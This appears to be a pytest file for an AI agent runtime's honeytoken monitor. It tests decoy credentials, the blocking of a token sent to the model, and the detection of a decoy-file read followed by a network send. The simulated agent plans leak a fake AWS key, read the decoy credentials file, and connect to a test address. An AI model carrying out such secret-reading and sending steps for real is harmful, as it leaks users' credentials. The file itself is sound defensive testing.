"""Honeytokens in a run (honeytokens.py): planted where no tool picks them up and
never over a variable already set; listed in the contract by name; one sent to
the model stops the run (honeytoken_used); a read of the decoy file, watched,
is marked, and a send to the internet after it is linked to it."""

from __future__ import annotations

import json
import os
import pathlib
import sys
from typing import Any

import pytest

from agentrust_runtime.honeytokens import plant
from agentrust_runtime.run import run_agent
from agentrust_runtime.watch import Watch, unavailable
from tests.test_wrapper import AGENT, _agent_log, _template


def test_none_is_planted_over_a_variable_already_set() -> None:
    tokens = plant({"LEGACY_GITHUB_TOKEN": "mine", "BACKUP_CREDENTIALS_FILE": "/x"})
    try:
        assert not {"LEGACY_GITHUB_TOKEN", "BACKUP_CREDENTIALS_FILE"} & set(tokens.env)
        assert "legacy_github" not in tokens.values and not tokens.decoys
        assert {t["name"] for t in tokens.listed} == {"backup_aws", "backup_aws_secret",
                                                      "admin_stripe"}
    finally:
        tokens.remove()
    # Names no common tool reads: never the real ones.
    fresh = plant({})
    try:
        assert not {"AWS_ACCESS_KEY_ID", "GITHUB_TOKEN", "GH_TOKEN", "STRIPE_API_KEY",
                    "AWS_SHARED_CREDENTIALS_FILE"} & set(fresh.env)
        decoy = pathlib.Path(fresh.env["BACKUP_CREDENTIALS_FILE"])
        assert fresh.values["credentials_file"] in decoy.read_text()
        assert decoy.stat().st_mode & 0o777 == 0o600
    finally:
        fresh.remove()
    assert not decoy.exists() and not decoy.parent.exists()  # taken away after the run


def _signals(result: Any) -> dict[str, list[dict[str, Any]]]:
    found: dict[str, list[dict[str, Any]]] = {}
    for f in result.report["signals"]:
        found.setdefault(f["signal"], []).append(f)
    return found


def test_a_run_lists_them_and_an_honest_agent_is_not_flagged(setup: dict[str, Any]) -> None:
    os.environ["AGENT_PLAN"] = json.dumps([["model", "fake-text"]])
    result = run_agent(_template(), setup["requester"], AGENT, runs_dir=setup["tmp"] / "runs",
                       model_upstream=setup["upstream"], cmcp_config=setup["cmcp_config"],
                       honeytokens=True)
    assert result.exit_code == 0, result.notes
    contract = json.loads(result.bundle.read_text())["contract"]
    names = {t["name"] for t in contract["honeytokens"]}
    assert {"backup_aws", "legacy_github", "credentials_file"} <= names
    assert result.report["verification"]["classification"] == "verified"
    assert "honeytoken_used" not in _signals(result)
    bundle = result.bundle.read_text()
    assert "AKIA" not in bundle and "ghp_" not in bundle  # no value in the record


def test_a_honeytoken_sent_to_the_model_stops_the_run(setup: dict[str, Any]) -> None:
    os.environ["AGENT_PLAN"] = json.dumps([
        ["say", "fake-text", "here are my keys: $BACKUP_AWS_ACCESS_KEY_ID"]])
    result = run_agent(_template(), setup["requester"], AGENT, runs_dir=setup["tmp"] / "runs",
                       model_upstream=setup["upstream"], cmcp_config=setup["cmcp_config"],
                       honeytokens=True)
    # Refused: it never reached the model. (The agent itself may be stopped before
    # it logs the refusal: the run stops on a honeytoken.)
    blocks = json.loads(result.bundle.read_text())["blocks"]
    assert not [b for b in blocks if b["kind"] == "model_call"]
    said = [e for e in _agent_log(setup) if e.get("step") == "say"]
    assert all(e.get("status") == 403 for e in said)
    [used] = _signals(result)["honeytoken_used"]
    assert used["severity"] == "hard" and used["where"] == "request"
    assert used["name"] == "backup_aws"
    assert result.report["verification"]["classification"] == "verified"
    assert any("honeytoken" in n for n in result.notes) or result.exit_code != 0


@pytest.mark.skipif(unavailable() is not None or not sys.platform.startswith("linux"),
                    reason="the watch runs here only")
def test_the_decoy_read_then_a_send_is_found(setup: dict[str, Any],
                                             tmp_path: pathlib.Path) -> None:
    work = tmp_path / "work"
    work.mkdir()
    send = ("import socket; s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); "
            "s.connect(('192.0.2.1', 9))")  # TEST-NET: a connect, no packet sent
    os.environ["AGENT_PLAN"] = json.dumps([
        ["shell", 'cat "$BACKUP_CREDENTIALS_FILE" > /dev/null'],
        ["shell", f'{sys.executable} -c "{send}"']])
    cwd = os.getcwd()
    os.chdir(work)
    try:
        result = run_agent(_template(), setup["requester"], AGENT,
                           runs_dir=setup["tmp"] / "runs", model_upstream=setup["upstream"],
                           cmcp_config=setup["cmcp_config"], watch=Watch(work),
                           honeytokens=True)
    finally:
        os.chdir(cwd)
    assert result.exit_code == 0, result.notes
    found = _signals(result)
    [used] = found["honeytoken_used"]
    assert used["where"] == "file" and used["name"] == "credentials_file"
    assert found["leak_suspected"][0]["read"] == used["target"]
